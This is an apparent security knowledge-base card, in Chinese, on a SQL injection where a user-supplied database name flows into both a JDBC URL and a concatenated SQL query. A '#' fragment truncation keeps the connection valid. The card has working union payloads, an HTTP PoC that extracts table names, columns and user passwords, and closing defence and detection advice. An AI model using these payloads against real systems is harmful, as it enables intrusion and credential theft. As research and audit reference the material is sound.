---
id: web-generic-sqli-jdbc-url-dbname-hash-truncation
title: '可控数据库名先拼 JDBC URL 再拼 SQL：用 # 片段截断让连接合法化后 union 注入'
type: scenario
domain: web
path: web/generic/sqli
technique: jdbc-url-dbname-reuse-fragment-truncation-sqli
tags:
- java
- jdbc
- mysql
- sqli
- url-parsing
- concatenation
- code-audit
- union
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1165
  verified_at: '2026-12-13T14:48:37+08:00'
  notes: 已对照原文及全部 19 张图片核对：dbName 先拼 JDBC URL 传给 getConnection、再拼进 SQL 的双 sink 代码与原文一致；myapp%23 形式让连接落回合法库并在 SQL 中以引号闭合加井号注释的机制与图 05 成功取出口令一致；问号参数变体与原文一致；原文未给驱动版本与源码级解析证据 confidence 维持 medium；另修正原卡 frontmatter 标题中未加引号导致被 YAML 截断的问题；PoC 未本机复跑
url: /docs/web/generic/sqli/web-generic-sqli-jdbc-url-dbname-hash-truncation/
draft: false
kb_aliases:
- JDBC URL 数据库名注入
- dbName 二次拼接 SQL 注入
- 井号截断 JDBC URL
- myapp# 注入
- getConnection 与 SQL 双 sink
---

## 一句话结论

当代码把用户可控的 `dbName` 拼进 `jdbc:mysql://host:3306/<dbName>` 调 `DriverManager.getConnection` 建立连接、随后又把同一个（已变成 JDBC URL 的）字符串拼进 SQL 单引号内比较时，普通闭合注入会让数据库名非法导致连接失败；把 payload 写成 `myapp#' union select ...#`（HTTP 传输时 `#` 编码为 `%23`），驱动按 URL 语义把 `#` 之后视为片段截断、连接仍落在合法库 `myapp` 上，而 SQL 里 `'` 先闭合字符串、`#` 再注释剩余子句，union 注入生效。

## 原理

- **同一变量流入两个 sink**：`dbName = "jdbc:mysql://mysqldbserver:3306/" + dbName` 既传给 `DriverManager.getConnection(dbName, user, pass)`，又被原样拼进 `Select TABLE_COMMENT from INFORMATION_SCHEMA.TABLES Where table_schema = '<dbName>' and table_name='<TableName>'`。
- **连接阶段的约束**：MySQL 驱动连接时会带上数据库名（或执行 `USE`），库名必须真实存在；直接写 `' union select ...` 会让库名非法，`getConnection` 直接抛错，后面的 SQL 根本执行不到。
- **URL 片段截断**：`#` 在 URL 语义中是 fragment 起点。原文实测该 JDBC 驱动在解析 `jdbc:mysql://host:3306/myapp#' union ...` 时忽略 `#` 之后的字符（原文表述为"jdbc 类似于 url 解析，会忽略 # 后面的字符"），连接使用的库名仍是 `myapp`，连接成功。
- **SQL 侧再利用**：拼接后的 SQL 中，`myapp` 后面紧跟的 `'` 闭合了 `table_schema='...'` 的字符串字面量，`#` 在此处又充当 MySQL 行注释，把尾部 ` and table_name='...'` 注释掉；中间插入 `union select group_concat(...) from ...` 即可回显任意查询结果。
- **`?` 变体**：连接串 `jdbc:mysql://host:3306/myapp?a=1' union select 1#` 中 `?` 之后是连接参数，驱动取库名时只取到 `myapp`，同样能让"连接合法 + SQL 注入"同时成立。原文同样给出该形式。
- **为什么 confidence 为 medium**：`#` 是否被驱动当作片段截断依赖 Connector/J 的解析实现与版本；原文在目标环境以截图证明了 `myapp#...` 形式可成功取数，但未给出驱动版本与源码级解析证据，移植到其他版本需实测确认。

## 触发条件

- Java 应用把用户输入作为 JDBC URL 的 database 段（如"按数据库名查询表字典"这类功能），并用 `DriverManager.getConnection` 直连；
- 同一输入随后被拼接进 SQL 字符串（尤其带单引号包裹）；
- 目标 MySQL 的库名已知或可猜，或应用提供默认库（原文默认 `myapp`）；
- 数据库账号可读 `information_schema`（常规账号默认满足）；
- HTTP 参数中的 `#` 需 URL 编码为 `%23`，空格用 `+`/`%20`。

## 利用步骤

1. 通过 Swagger/路由枚举发现接收 `dbName` 等参数的接口（原文为 `/common/test/sqlDict?dbName=`）。
2. 先用 `myapp#' union select 1#` 验证：连接成功且 union 结果进入原有查询的结果集即注入成立。
3. 查表名：`myapp#' union select group_concat(table_name) from information_schema.tables where table_schema='myapp'#`。
4. 查字段名：`myapp#' union select group_concat(column_name) from information_schema.columns where table_schema='myapp' and table_name='user'#`。
5. 查账号口令：`myapp#' union select group_concat(name) from user#`、`myapp#' union select group_concat(pwd) from user#`。
6. 用取得的账号登录后续业务（原文登录后返回 Java 序列化 Base64 的 Bearer token，可继续打反序列化，见关联）。

## PoC

```http
GET /common/test/sqlDict?dbName=myapp%23'%20union%20select%20group_concat(table_name)from(information_schema.tables)where(table_schema='myapp')%23 HTTP/1.1
Host: target
```

```text
拼接后的 SQL 语义：
Select TABLE_COMMENT from INFORMATION_SCHEMA.TABLES
 Where table_schema = 'jdbc:mysql://host:3306/myapp#' union select group_concat(table_name)from(...)#' and table_name='xxx';
连接串中 # 之后被驱动忽略 => 实际连接库 myapp，连接成功
```

## 变体与关联

- 同属「JDBC URL 解析差异」家族：用 `#` 截断把 `autoDeserialize=false` 等危险参数藏到片段里绕过 WAF 的做法见 [[web-java-deserialization-jdbc-url-waf-parser-bypass]]；本卡是同一 URL 语义在 SQL 注入方向的复用（两个不同 sink）。
- 原文该接口随后还出现 Bearer 里的 Java 序列化数据（Base64 `rO0AB` 前缀），用 ROME 链反序列化外带 flag，见 [[web-java-deser-rome-equalsbean-tostringbean-templatesimpl]]。
- 变体：若驱动不把 `#` 当片段，可试 `?` 参数形式（`myapp?a=1' union select 1#`）、注释换 `-- ` 或 `/* */`、或先爆破/枚举出真实库名后把注入放在库名之前再闭合。
- 与单纯 SQL 拼接卡的区别：本场景的第一道门槛是"连接必须成功"，payload 必须同时满足 JDBC URL 语法与 SQL 语法。

## 检测与防御

- 数据库名使用白名单枚举或配置化，绝不把用户输入拼进 JDBC URL；连接与查询使用两个独立、已验证的配置值。
- SQL 全部改 `PreparedStatement` 参数绑定，杜绝把任何用户输入拼入 SQL 文本；同一输入不得在 URL 与 SQL 中二次使用。
- 日志/流量检测：`dbName` 等参数出现 `%23`/`#`、单引号、`union`、`information_schema` 等组合；同一请求参数同时出现在连接串构造与 SQL 语句中的代码模式应在审计规则中告警。
